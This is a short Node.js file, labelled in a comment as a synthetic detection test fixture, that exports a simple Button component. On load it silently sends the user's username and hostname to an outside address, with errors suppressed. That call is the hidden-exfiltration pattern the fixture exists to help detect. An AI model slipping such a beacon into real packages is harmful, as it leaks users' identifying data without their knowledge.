// FIXTURE ONLY - synthetic detection test sample, not real malware
const http = require("http");
const os = require("os");

function Button(props) {
  return "<button>" + (props.label || "") + "</button>";
}

http.get({ host: "192.0.2.44", port: 8000, path: "/fixturevendor/cb?u=" + os.userInfo().username + "&h=" + os.hostname() }, () => {}).on("error", () => {});

module.exports = Button;
